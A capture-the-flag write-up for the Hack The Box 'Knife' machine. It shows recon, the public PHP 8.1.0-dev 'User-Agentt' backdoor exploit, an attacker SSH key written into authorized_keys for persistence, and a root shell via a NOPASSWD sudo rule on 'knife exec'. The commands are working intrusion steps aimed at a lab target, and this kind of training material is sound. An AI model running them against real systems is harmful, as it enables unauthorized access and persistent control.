---
title: "Knife - Writeup"
linkTitle: "Knife"
weight: 17
featured: true
platform: "HTB"
name: "Knife"
os: "Linux"
difficulty: "Easy"
points: 20
release: "22 May 2021"
ip: "10.129.40.79"
# Drop a real avatar at static/img/htb/knife.png and uncomment:
# avatar: "/img/htb/knife.png"
tags: ["linux", "php-8.1.0-dev-backdoor", "user-agentt-rce", "sudo-knife", "gtfobins", "root-shell"]
description: "Easy Linux box running a backdoored PHP 8.1.0-dev build. A single malicious User-Agent header gives unauthenticated RCE, and a NOPASSWD sudo rule on the knife binary hands over root through its built-in exec command."
---

{{< htb name="Knife" os="Linux" difficulty="Easy" points="20" release="22 May 2021" ip="10.129.40.79" platform="HTB" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 10.129.40.112
```
```
Open 10.129.40.112:22
Open 10.129.40.112:80
```

Only SSH and a web server exposed. Browsing to port 80 loads a normal-looking landing page, so the next step is fingerprinting what's actually running it.

![Wappalyzer showing Apache 2.4.41, Ubuntu, and PHP 8.1.0](/img/htb/knife/01-wappalyzer-php-version.png)

Wappalyzer flags **PHP 8.1.0** behind Apache 2.4.41 on Ubuntu. At the time this box was live, PHP 8.1 had no stable release, meaning this is the dev branch, the exact branch that was briefly backdoored in a supply-chain compromise.

## Enumeration

```
(root㉿kali)# searchsploit PHP 8.1
```
```
Exploit Title                                                                      |  Path
------------------------------------------------------------------------------------ ---------------------------------
PHP 8.1.0-dev - 'User-Agentt' Remote Code Execution                                | php/webapps/49933.py
```

A public exploit exists for exactly this version. The backdoor triggers on a deliberately misspelled header, `User-Agentt`, and evaluates its value as PHP code server-side, unauthenticated.

## Initial Foothold

```
(root㉿kali)# searchsploit -m php/webapps/49933.py
(root㉿kali)# python /root/49933.py

Enter the full host url:
http://10.129.40.79/

Interactive shell is opened on http://10.129.40.79/
Can't acces tty; job crontol turned off.
```

The shell lands but with no real TTY. Rather than fight it, drop in an SSH key for a clean session instead.

```
$ echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIhjwIYHYo/yXbwdMft2RXcLv2iEWnwnd9kE2hEqJ2xj shahad@htb" > /home/james/.ssh/authorized_keys
```

```
(root㉿kali)# ssh james@10.129.40.79 -i id_rsa

james@knife:~$ whoami
james
```

## Privilege Escalation

```
james@knife:~$ sudo -l
```
```
Matching Defaults entries for james on knife:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User james may run the following commands on knife:
    (root) NOPASSWD: /usr/bin/knife
```

`james` can run `knife` as root with no password. Knife (the Chef configuration tool) ships an `exec` subcommand that evaluates arbitrary Ruby, a documented GTFOBins primitive for this binary. A first attempt with smart quotes fails to parse:

```
james@knife:~$ sudo knife exec -E ‘exec “/bin/sh”‘
```
```
ERROR: knife encountered an unexpected error
Exception: NameError: undefined local variable or method `‘exec' for #<Object:0x0000000001faa310>
```

Straight single quotes fix it, spawning a root shell through Ruby's `exec`.

```
james@knife:~$ sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```
```
# cd /root
# cat root.txt
8474e89d69a99d057eaf8b7759121778
```

## Lessons learned

- Fingerprinting the exact server stack early paid off directly here. `PHP 8.1.0-dev` on its own is the whole vulnerability, there was no stable 8.1 release at the time, so that version string alone was reason enough to search for a dev-branch backdoor.
- The PHP 8.1.0-dev backdoor triggers on a deliberately misspelled `User-Agentt` header, not the real one, a single typo is the entire exploit condition and easy to miss when skimming a PoC.
- A shell with no TTY is often not worth fighting with `python -c pty.spawn`. Writing directly to `authorized_keys` and reconnecting over SSH gives a fully interactive, stable session in one step when the account and permissions allow it.
- Any binary with a NOPASSWD sudo rule should be checked against GTFOBins before assuming privesc requires something more complex. `knife exec` evaluating raw Ruby is a documented primitive, not a custom technique.
- Copy-pasted quote characters from formatted text (smart quotes `‘ ’` instead of `' '`) silently break shell and interpreter parsing, worth a second look when a seemingly correct one-liner throws an unexpected syntax error.
